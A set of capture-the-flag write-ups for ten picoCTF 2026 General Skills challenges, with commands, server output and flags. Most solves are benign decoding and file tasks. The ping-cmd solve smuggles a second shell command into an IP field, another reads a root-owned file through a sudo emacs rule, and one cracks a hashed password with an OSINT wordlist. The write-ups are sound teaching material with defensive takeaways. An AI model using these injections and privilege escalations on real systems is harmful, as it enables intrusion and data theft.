# General Skills in CTFs — Write-ups

**Platform:** CyLab Security Academy

**Original source:** picoCTF 2026

**Category:** General Skills

**Session:** 0. Fundamentals and Ethics, session 2

**Meeting:** 2026-11-29

> Hosts, ports, passwords, and the trailing id inside a flag can vary by
> challenge instance. Each section records the instance used for that solve.
> Where the instance port was not recorded, the command uses `<port>`.

## Contents

1. [Undo](#1-undo)
2. [My Git](#2-my-git)
3. [Bytemancy 1](#3-bytemancy-1)
4. [Printer Shares](#4-printer-shares)
5. [ping-cmd](#5-ping-cmd)
6. [bytemancy 0](#6-bytemancy-0)
7. [Piece by Piece](#7-piece-by-piece)
8. [SUDO MAKE ME A SANDWICH](#8-sudo-make-me-a-sandwich)
9. [Password Profiler](#9-password-profiler)
10. [MultiCode](#10-multicode)

---

## 1. Undo

**Author:** Yahaya Meddy

**Difficulty:** Easy

**Prompt:** Can you reverse a series of Linux text transformations to recover the original flag?

The server calls the session the Text Transformations Challenge. At each step it prints the current string and a hint naming the transform that was just applied. Enter only the Linux command that undoes that step. The server feeds the current string into the command, so do not paste the flag text onto the command line.

### Command line

```text
picoctf 2026 sharp777-academy@webshell:~$ nc xebec.cylabacademy.net 48104
===Welcome to the Text Transformations Challenge!===

Your goal: step by step, recover the original flag.
At each step, you'll see the transformed flag and a hint.
Enter the correct Linux command to reverse the last transformation.

--- Step 1 ---
Current flag: KTQ4czA3M3M4LWZhMDFnQHplMHNmYTRlRy1nazNnLXRhMWZlcmlyRShsenJxbnBu
Hint: Base64 encoded the string.
Enter the Linux command to reverse it: base64 -d
Correct!

--- Step 2 ---
Current flag: )48s073s8-fa01g@ze0sfa4eG-gk3g-ta1ferirE(lzrqnpn
Hint: Reversed the text.
Enter the Linux command to reverse it: rev
Correct!

--- Step 3 ---
Current flag: npnqrzl(Eriref1at-g3kg-Ge4afs0ez@g10af-8s370s84)
Hint: Replaced underscores with dashes.
Enter the Linux command to reverse it: tr '-' '_'
Correct!

--- Step 4 ---
Current flag: npnqrzl(Eriref1at_g3kg_Ge4afs0ez@g10af_8s370s84)
Hint: Replaced curly braces with parentheses.
Enter the Linux command to reverse it: tr '()' '{}'
Correct!

--- Step 5 ---
Current flag: npnqrzl{Eriref1at_g3kg_Ge4afs0ez@g10af_8s370s84}
Hint: Applied ROT13 to letters.
Enter the Linux command to reverse it: tr 'A-Za-z' 'N-ZA-Mn-za-m'
Correct!

Congratulations! You've recovered the original flag:
>>> academy{Revers1ng_t3xt_Tr4nsf0rm@t10ns_8f370f84}
```

### Solution

| Step | Current flag before the command | Hint | Command |
| --- | --- | --- | --- |
| 1 | `KTQ4czA3M3M4LWZhMDFnQHplMHNmYTRlRy1nazNnLXRhMWZlcmlyRShsenJxbnBu` | Base64 encoded the string | `base64 -d` |
| 2 | `)48s073s8-fa01g@ze0sfa4eG-gk3g-ta1ferirE(lzrqnpn` | Reversed the text | `rev` |
| 3 | `npnqrzl(Eriref1at-g3kg-Ge4afs0ez@g10af-8s370s84)` | Replaced underscores with dashes | `tr '-' '_'` |
| 4 | `npnqrzl(Eriref1at_g3kg_Ge4afs0ez@g10af_8s370s84)` | Replaced curly braces with parentheses | `tr '()' '{}'` |
| 5 | `npnqrzl{Eriref1at_g3kg_Ge4afs0ez@g10af_8s370s84}` | Applied ROT13 to letters | `tr 'A-Za-z' 'N-ZA-Mn-za-m'` |

`rev` takes no arguments. `base64 -d` decodes standard input.

The hint prints the forward command. For `tr`, undo it by swapping the two sets. After underscores were changed to dashes, `tr '-' '_'` puts the underscores back. After `{` and `}` were changed to `(` and `)`, `tr '()' '{}'` puts the braces back. ROT13 is its own inverse, so the same letter map works in both directions.

### Flag

```text
academy{Revers1ng_t3xt_Tr4nsf0rm@t10ns_8f370f84}
```

The platform marked this flag correct.

**Takeaway:** Read the hint as the transform that was applied, then enter the command that reverses it. `base64 -d`, `rev`, and ROT13 each undo themselves. `tr` is undone by swapping its two character sets.

---

## 2. My Git

**Author:** Darkraicg492

**Difficulty:** Easy

**Prompt:** I have built my own Git server with my own rules! You can clone the challenge repo using the command below. Check the README to get your flag!

**Hint:** How do you specify your Git username and email?

The problem page prints a clone URL and a password for the current instance. This solve used `ssh://git@xebec.cylabacademy.net:39807/git/challenge.git` and password `2c102d6a`. The password is typed at the SSH prompt and is not echoed.

### Command line

````text
sharp777-academy@webshell:~$ git clone ssh://git@xebec.cylabacademy.net:39807/git/challenge.git
Cloning into 'challenge'...
The authenticity of host '[xebec.cylabacademy.net]:39807 ([77.113.98.131]:39807)' can't be established.
ED25519 key fingerprint is: SHA256:1odBG5QS6s8zkw/oWmi0D5GNF7TlseIjzjR/3WUihM4
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[xebec.cylabacademy.net]:39807' (ED25519) to the list of known hosts.
git@xebec.cylabacademy.net's password:
remote: Enumerating objects: 3, done.
remote: Counting objects: 100% (3/3), done.
remote: Compressing objects: 100% (2/2), done.
remote: Total 3 (delta 0), reused 0 (delta 0), pack-reused 0
Receiving objects: 100% (3/3), done.
sharp777-academy@webshell:~$ cd challenge/
sharp777-academy@webshell:~/challenge$ cat README.md
# MyGit

### If you want the flag, make sure to push the flag!

Only flag.txt pushed by ```root:root@academy``` will be updated with the flag.

GOOD LUCK!
sharp777-academy@webshell:~/challenge$ git config user.name "root"
sharp777-academy@webshell:~/challenge$ git config user.email "root@academy"
sharp777-academy@webshell:~/challenge$ echo "flag" > flag.txt
sharp777-academy@webshell:~/challenge$ git add flag.txt
sharp777-academy@webshell:~/challenge$ git commit -m "add flag"
[master 64e32a1] add flag
 1 file changed, 1 insertion(+)
 create mode 100644 flag.txt
sharp777-academy@webshell:~/challenge$ git push origin master
git@xebec.cylabacademy.net's password:
Enumerating objects: 4, done.
Counting objects: 100% (4/4), done.
Delta compression using up to 2 threads
Compressing objects: 100% (2/2), done.
Writing objects: 100% (3/3), 264 bytes | 264.00 KiB/s, done.
Total 3 (delta 0), reused 0 (delta 0), pack-reused 0 (from 0)
remote: Author matched and flag.txt found in commit...
remote: Congratulations! You have successfully impersonated the root user
remote: Here's your flag: academy{1mp3rs0n4t4_g17_345y_f382bd68}
To ssh://xebec.cylabacademy.net:39807/git/challenge.git
   3004e4e..64e32a1  master -> master
````

### Solution

`README.md` says the server updates `flag.txt` only when the commit author is `root:root@academy`. Set that name and email inside the cloned repository, then commit `flag.txt` and push it. Run `git config` without `--global` so the identity applies to this repository.

| Step | Command |
| --- | --- |
| 1 | `git clone ssh://git@xebec.cylabacademy.net:39807/git/challenge.git` |
| 2 | `cd challenge` |
| 3 | `cat README.md` |
| 4 | `git config user.name "root"` |
| 5 | `git config user.email "root@academy"` |
| 6 | `echo "flag" > flag.txt` |
| 7 | `git add flag.txt` |
| 8 | `git commit -m "add flag"` |
| 9 | `git push origin master` |

Enter password `2c102d6a` at both password prompts. Type `yes` when SSH asks whether to trust the server key.

### Flag

```text
academy{1mp3rs0n4t4_g17_345y_f382bd68}
```

**Takeaway:** `git config user.name` and `git config user.email` set the author recorded on the next commit. This server checks that author before it returns the flag.

---

## 3. Bytemancy 1

**Author:** LT 'syreal' Jones

**Difficulty:** Easy

**Prompt:** Can you conjure the right bytes?

**Hint:** No copy-pasta, please — use Python!

The server asks for ASCII decimal 101, repeated 1751 times, with no spaces. Decimal 101 is the letter `e`, which is hex `0x65`. This solve used `chatelaine.cylabacademy.net` port `41252`.

### Command line

```text
sharp777-academy@webshell:~$ python3 -c 'print("\x65" * 1751)' | nc chatelaine.cylabacademy.net 41252
⊹──────[ BYTEMANCY-1 ]──────⊹
Send me ASCII DECIMAL 101 1751 times, side-by-side, no space.
==> academy{h0w_m4ny_e's???_17ac1ce5}
```

### Solution

`"\x65" * 1751` builds a string of 1751 `e` bytes. `print` writes that string, and the pipe sends it to the challenge server. The hint says to generate the string in Python rather than paste it by hand.

| Step | Command |
| --- | --- |
| 1 | `python3 -c 'print("\x65" * 1751)' \| nc chatelaine.cylabacademy.net 41252` |

### Flag

```text
academy{h0w_m4ny_e's???_17ac1ce5}
```

**Takeaway:** ASCII decimal 101 is `e`. Repeat that byte in Python and pipe the result to `nc`.

---

## 4. Printer Shares

**Author:** Janice He

**Difficulty:** Easy

**Prompt:** Oops! Someone accidentally sent an important file to a network printer — can you retrieve it from the print server?

**Hint:** `smbclient` and `smbutil` are good tools. The `smbclient` manual is [smbclient(1)](https://www.samba.org/samba/docs/current/man-html/smbclient.1.html).

The problem page names the printer port for the current instance. This solve used `chatelaine.cylabacademy.net` port `27421`. `-N` opens the share with no password, which matches the public guest share.

### Command line

```text
sharp777-academy@webshell:~$ smbclient -L //chatelaine.cylabacademy.net -p 27421 -N

        Sharename       Type      Comment
        ---------       ----      -------
        shares          Disk      Public Share With Guests
        IPC$            IPC       IPC Service (Samba 4.19.5-Ubuntu)
SMB1 disabled -- no workgroup available
sharp777-academy@webshell:~$ smbclient //chatelaine.cylabacademy.net/shares -p 27421 -N
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Wed Sep 23 07:02:27 2026
  ..                                  D        0  Wed Sep 23 07:02:27 2026
  dummy.txt                           N     1142  Wed Sep 23 00:59:21 2026
  flag.txt                            N       37  Wed Sep 23 07:02:27 2026

                65536 blocks of size 1024. 60000 blocks available
smb: \> get flag.txt
getting file \flag.txt of size 37 as flag.txt (9.0 KiloBytes/sec) (average 9.0 KiloBytes/sec)
sharp777-academy@webshell:~$ cat flag.txt
academy{5mb_pr1nter_5h4re5_3ef3d817}
```

### Solution

`-L` lists the shares. The useful one is `shares`, described as a public share with guests. Connect to that share, download `flag.txt`, and print it.

| Step | Command |
| --- | --- |
| 1 | `smbclient -L //chatelaine.cylabacademy.net -p 27421 -N` |
| 2 | `smbclient //chatelaine.cylabacademy.net/shares -p 27421 -N` |
| 3 | `ls` |
| 4 | `get flag.txt` |
| 5 | `cat flag.txt` |

`ls` and `get` are typed at the `smb: \>` prompt. Leave that prompt before running `cat` in the shell.

### Flag

```text
academy{5mb_pr1nter_5h4re5_3ef3d817}
```

**Takeaway:** `smbclient -L` finds guest shares. `smbclient //host/share -N` connects without a password, and `get` downloads a file from that share.

---

## 5. ping-cmd

**Difficulty:** Easy

**Prompt:** Can you make the server reveal its secrets? It seems to be able to ping Google DNS, but what happens if you get a little creative with your input?

**Service:** `nc chatelaine.cylabacademy.net <port>`

The service asks for an IP address and says it only allows `8.8.8.8`. It runs one `ping` command per connection, and the address is placed into a shell command. A semicolon runs a second command after `ping`.

### Command line

```sh
echo '8.8.8.8; cat flag.txt' | nc chatelaine.cylabacademy.net <port>
```

`8.8.8.8; ls` on an earlier connection listed `flag.txt` and `script.sh`. The flag has to be read in that same single connection, because the service does not stay open.

### Solution

| Step | Command |
| --- | --- |
| 1 | `echo '8.8.8.8; cat flag.txt' \| nc chatelaine.cylabacademy.net <port>` |

### Flag

```text
academy{p1nG_c0mm@nd_3xpL0it_su33essFuL_fe3fac88}
```

The platform marked this flag correct.

**Takeaway:** Check that an address matches a strict IP format before using it. Run `ping` with a fixed argument list, as in `subprocess.run(["ping", "-c", "1", ip], shell=False)`, so the input cannot start another shell command.

---

## 6. bytemancy 0

**Difficulty:** Easy

**Prompt:** Can you conjure the right bytes?

**Hint:** Solving this with a one-liner will help with the next challenge in this series.

**Service:** `nc chatelaine.cylabacademy.net <port>`

The downloaded `app.py` compares the input with `"\x65\x65\x65\x65"` (`eeee`, four ASCII decimal 101s). Sending `eeee` to the live service is rejected. The live prompt changes the count of codes on each connection. One session asked for three `101`s, which is `eee`. Read the prompt, then build the answer from the numbers it prints.

### Command line

```python
import socket, re, time
s = socket.create_connection(("chatelaine.cylabacademy.net", PORT))
time.sleep(1.2)
banner = s.recv(65535).decode(errors="replace")
nums = re.findall(r"\d+", banner.split("DECIMAL")[-1].split("side")[0])
answer = "".join(chr(int(n)) for n in nums)
s.sendall(answer.encode() + b"\n")
time.sleep(1.2)
print(s.recv(65535).decode(errors="replace"))
```

Replace `PORT` with the port from the launched instance.

### Solution

| Step | Command |
| --- | --- |
| 1 | Read the `ASCII DECIMAL` list from the banner |
| 2 | Turn each decimal into a character with `chr` and send that string plus a newline |

### Flag

```text
academy{pr1n74813_ch4r5_1bf9257c}
```

The platform marked this flag correct.

**Takeaway:** The downloaded source is one example. Parse the live prompt on each connection. Bytemancy 1 uses the same idea with a fixed prompt: ASCII 101, 1751 times.

---

## 7. Piece by Piece

**Difficulty:** Easy

**Prompt:** After logging in, you will find multiple file parts in your home directory. These parts need to be combined and extracted to reveal the flag.

**Access:** `ssh ctf-player@chatelaine.cylabacademy.net -p <port>` with the password issued for the instance.

Home contains `instructions.txt` and `part_aa` through `part_ae`, the default names from `split`. The instructions say the flag is a password-protected zip split into parts, and the password is `supersecret`.

### Command line

```sh
cat ~/part_a? > /tmp/c.zip
od -An -tx1 -N4 /tmp/c.zip
python3 -c 'import zipfile; z=zipfile.ZipFile("/tmp/c.zip"); print(z.namelist()); z.extractall(pwd=b"supersecret")'
cat /tmp/flag.txt
```

The first four bytes are `50 4b 03 04`, the ZIP signature. `extractall` writes `flag.txt`.

### Solution

| Step | Command |
| --- | --- |
| 1 | `ssh ctf-player@chatelaine.cylabacademy.net -p <port>` |
| 2 | `cat ~/part_a? > /tmp/c.zip` |
| 3 | `od -An -tx1 -N4 /tmp/c.zip` |
| 4 | `python3 -c 'import zipfile; z=zipfile.ZipFile("/tmp/c.zip"); print(z.namelist()); z.extractall(pwd=b"supersecret")'` |
| 5 | `cat /tmp/flag.txt` |

### Flag

```text
academy{z1p_and_spl1t_f1l3s_4r3_fun_fb11ace9}
```

The platform marked this flag correct.

**Takeaway:** `split` parts go back together with `cat` in name order. `50 4b 03 04` identifies a ZIP file before you extract it.

---

## 8. SUDO MAKE ME A SANDWICH

**Difficulty:** Easy

**Prompt:** Can you read the flag? I think you can!

**Hint:** What is sudo?

**Access:** `ssh ctf-player@xebec.cylabacademy.net -p <port>` with the password issued for the instance.

`flag.txt` is owned by root and is not readable as `ctf-player`. `sudo -l` shows that `ctf-player` may run `/bin/emacs` as root without a password. Emacs can read a file in batch mode. The command used here is the one listed for this case on [GTFOBins: emacs](https://gtfobins.github.io/gtfobins/emacs/).

### Command line

```sh
sudo -l
ls -la
sudo /bin/emacs -Q --batch --eval '(princ (with-temp-buffer (insert-file-contents "/home/ctf-player/flag.txt") (buffer-string)))'
```

### Solution

| Step | Command |
| --- | --- |
| 1 | `ssh ctf-player@xebec.cylabacademy.net -p <port>` |
| 2 | `sudo -l` |
| 3 | `sudo /bin/emacs -Q --batch --eval '(princ (with-temp-buffer (insert-file-contents "/home/ctf-player/flag.txt") (buffer-string)))'` |

### Flag

```text
academy{ju57_5ud0_17_c3de3a9c}
```

The platform marked this flag correct.

**Takeaway:** A `NOPASSWD` sudo rule for an editor can read files the account cannot open itself. Limit sudo rules to specific programs that do not read arbitrary files or start a shell.

---

## 9. Password Profiler

**Difficulty:** Easy

**Prompt:** We intercepted a suspicious file. It only contains its SHA-1 hash. Using OSINT, generate a custom password list and recover the original password by matching its hash.

**Files:** `userinfo.txt`, `hash.txt`, `check_password.py`

`userinfo.txt` is the profile. `hash.txt` contains `3d92bc3071ba0fb04cf57eaabc3d23135dbce2d0`. `check_password.py` hashes each line of a wordlist and, on a match, prints `academy{<password>}`. The script comment says the list was generated with CUPP. CUPP on this shell was `/usr/local/bin/cupp`.

| Field | Value |
| --- | --- |
| First name | Alice |
| Surname | Johnson |
| Nickname | AJ |
| Birthdate | 15-07-1990 |
| Partner | Bob |
| Child | Charlie |

### Command line

```sh
printf 'alice\njohnson\naj\n15071990\nbob\n\n\ncharlie\n\n\n\n\nn\ny\ny\ny\n' | cupp -i
python3 -c 'import hashlib; t=open("hash.txt").read().strip(); print(next(l.strip() for l in open("alice.txt",encoding="utf-8",errors="ignore") if hashlib.sha1(l.strip().encode()).hexdigest()==t))'
```

`cupp -i` writes `alice.txt`. The matching line is `aliceaj7515`.

### Solution

| Step | Command |
| --- | --- |
| 1 | Feed the profile to `cupp -i` |
| 2 | Compare SHA-1 of each candidate with `hash.txt` |

### Flag

```text
academy{aliceaj7515}
```

The platform marked this flag correct.

**Takeaway:** A wordlist built from a person's public details can match a password that a generic list misses. A password should not be built from those details.

---

## 10. MultiCode

**Difficulty:** Easy

**Prompt:** We intercepted a suspiciously encoded message. No encryption, just multiple layers of obfuscation.

**Artifact:** `message.txt` (101 bytes)

```text
NmU3MDZlNzE3MjdhNmMyNTM3NDI2MTcyNjY2NzcyNzE1ZjcyNjE3MDMwNzE3NjYxNzQ1ZjM4MzYzOTM3NzA3MDczMzIyNTM3NDQ=
```

The trailing `=` and the alphabet identify Base64. Each command peels one layer: Base64, then hexadecimal, then URL encoding, then ROT13. `%7B` and `%7D` are `{` and `}`. Decode the URL encoding before ROT13 so those braces stay braces.

### Command line

```sh
base64 -d message.txt
base64 -d message.txt | xxd -r -p
base64 -d message.txt | xxd -r -p | python3 -c "import sys,urllib.parse,codecs; print(codecs.decode(urllib.parse.unquote(sys.stdin.read()),'rot13'))"
```

The second command prints `npnqrzl%7Barfgrq_rap0qvat_8697pps2%7D`. `npnqrzl` is ROT13 of `academy`.

### Solution

| Layer | Undo with |
| --- | --- |
| 1 | `base64 -d` |
| 2 | `xxd -r -p` |
| 3 | URL-decode `%7B` and `%7D` |
| 4 | ROT13 |

The encoding order was flag, ROT13, URL encoding, hexadecimal, Base64.

### Flag

```text
academy{nested_enc0ding_8697ccf2}
```

The platform marked this flag correct.

**Takeaway:** `=` with the Base64 alphabet marks Base64. Pairs of `0-9a-f` mark hex. `%` followed by two hex digits marks URL encoding. Letters that are readable but shifted by 13 places mark ROT13.

---

## Summary

| # | Challenge | Flag |
| --- | --- | --- |
| 1 | Undo | `academy{Revers1ng_t3xt_Tr4nsf0rm@t10ns_8f370f84}` |
| 2 | My Git | `academy{1mp3rs0n4t4_g17_345y_f382bd68}` |
| 3 | Bytemancy 1 | `academy{h0w_m4ny_e's???_17ac1ce5}` |
| 4 | Printer Shares | `academy{5mb_pr1nter_5h4re5_3ef3d817}` |
| 5 | ping-cmd | `academy{p1nG_c0mm@nd_3xpL0it_su33essFuL_fe3fac88}` |
| 6 | bytemancy 0 | `academy{pr1n74813_ch4r5_1bf9257c}` |
| 7 | Piece by Piece | `academy{z1p_and_spl1t_f1l3s_4r3_fun_fb11ace9}` |
| 8 | SUDO MAKE ME A SANDWICH | `academy{ju57_5ud0_17_c3de3a9c}` |
| 9 | Password Profiler | `academy{aliceaj7515}` |
| 10 | MultiCode | `academy{nested_enc0ding_8697ccf2}` |

---

## Command cheat sheet

Manual pages are from [Linux man-pages](https://man7.org/linux/man-pages/).

| Command | Manual | Purpose |
| --- | --- | --- |
| `nc xebec.cylabacademy.net 48104` | [ncat(1)](https://man7.org/linux/man-pages/man1/ncat.1.html) | Connect to this challenge instance over TCP |
| `base64 -d` | [base64(1)](https://man7.org/linux/man-pages/man1/base64.1.html) | Decode Base64 from standard input |
| `rev` | [rev(1)](https://man7.org/linux/man-pages/man1/rev.1.html) | Reverse each line of standard input |
| `tr 'SET1' 'SET2'` | [tr(1)](https://man7.org/linux/man-pages/man1/tr.1.html) | Replace characters in `SET1` with the matching characters in `SET2` |
| `tr '-' '_'` | [tr(1)](https://man7.org/linux/man-pages/man1/tr.1.html) | Put underscores back after dashes replaced them |
| `tr '()' '{}'` | [tr(1)](https://man7.org/linux/man-pages/man1/tr.1.html) | Put curly braces back after parentheses replaced them |
| `tr 'A-Za-z' 'N-ZA-Mn-za-m'` | [tr(1)](https://man7.org/linux/man-pages/man1/tr.1.html) | Apply ROT13 to letters |
| `git clone <url>` | [git-clone(1)](https://man7.org/linux/man-pages/man1/git-clone.1.html) | Copy a remote Git repository |
| `git config user.name` | [git-config(1)](https://man7.org/linux/man-pages/man1/git-config.1.html) | Set the name recorded on new commits |
| `git config user.email` | [git-config(1)](https://man7.org/linux/man-pages/man1/git-config.1.html) | Set the email recorded on new commits |
| `echo "flag" > flag.txt` | [echo(1)](https://man7.org/linux/man-pages/man1/echo.1.html) | Write text into a file |
| `git add flag.txt` | [git-add(1)](https://man7.org/linux/man-pages/man1/git-add.1.html) | Stage a file for the next commit |
| `git commit -m "add flag"` | [git-commit(1)](https://man7.org/linux/man-pages/man1/git-commit.1.html) | Record the staged file as a commit |
| `git push origin master` | [git-push(1)](https://man7.org/linux/man-pages/man1/git-push.1.html) | Send the commit to the remote repository |
| `cat README.md` | [cat(1)](https://man7.org/linux/man-pages/man1/cat.1.html) | Print a file |
| `python3 -c '...' \| nc host port` | [bash(1)](https://man7.org/linux/man-pages/man1/bash.1.html), [ncat(1)](https://man7.org/linux/man-pages/man1/ncat.1.html) | Build a byte string in Python and send it over TCP |
| `smbclient -L //host -p port -N` | [smbclient(1)](https://www.samba.org/samba/docs/current/man-html/smbclient.1.html) | List SMB shares on a custom port with no password |
| `smbclient //host/shares -p port -N` | [smbclient(1)](https://www.samba.org/samba/docs/current/man-html/smbclient.1.html) | Open a guest SMB share |
| `get flag.txt` | [smbclient(1)](https://www.samba.org/samba/docs/current/man-html/smbclient.1.html) | Download a file from the `smb: \>` prompt |
| `ping` | [ping(8)](https://man7.org/linux/man-pages/man8/ping.8.html) | Send ICMP echo requests |
| `ssh ctf-player@host -p <port>` | [ssh(1)](https://man7.org/linux/man-pages/man1/ssh.1.html) | Log in to the challenge shell |
| `cat ~/part_a?` | [cat(1)](https://man7.org/linux/man-pages/man1/cat.1.html), [bash(1)](https://man7.org/linux/man-pages/man1/bash.1.html) | Join `split` parts in name order |
| `split` | [split(1)](https://man7.org/linux/man-pages/man1/split.1.html) | Break a file into `part_aa`, `part_ab`, and so on |
| `od -An -tx1 -N4` | [od(1)](https://man7.org/linux/man-pages/man1/od.1.html) | Print the first bytes of a file in hex |
| `sudo -l` | [sudo(8)](https://man7.org/linux/man-pages/man8/sudo.8.html) | List the commands this account may run as root |
| `sudo /bin/emacs -Q --batch` | [sudo(8)](https://man7.org/linux/man-pages/man8/sudo.8.html), [Emacs manual](https://www.gnu.org/software/emacs/manual/html_node/emacs/index.html) | Run Emacs as root and print a file |
| `sha1sum` | [sha1sum(1)](https://man7.org/linux/man-pages/man1/sha1sum.1.html) | Compute a SHA-1 digest |
| `xxd -r -p` | — | Turn a hex string back into bytes |

The session command is `nc`. [man7.org](https://man7.org/linux/man-pages/man1/) does not publish an `nc(1)` page. [ncat(1)](https://man7.org/linux/man-pages/man1/ncat.1.html) is the netcat manual on that site, and `ncat host port` makes the same kind of TCP connection. That index also has no `python3(1)`, `smbclient(1)`, `emacs(1)`, `xxd(1)`, or `cupp(1)` page. [bash(1)](https://man7.org/linux/man-pages/man1/bash.1.html) documents the pipe (`|`) that connects `python3` to `nc`. The Samba project publishes [smbclient(1)](https://www.samba.org/samba/docs/current/man-html/smbclient.1.html), which covers `-L`, `-p`, `-N`, and the `ls` and `get` commands used at the `smb: \>` prompt. Emacs is documented in the [GNU Emacs manual](https://www.gnu.org/software/emacs/manual/html_node/emacs/index.html). `od(1)` is the hex viewer on man7.org; `xxd -r -p` is the hex decode used in MultiCode. CUPP has no page on man7.org.
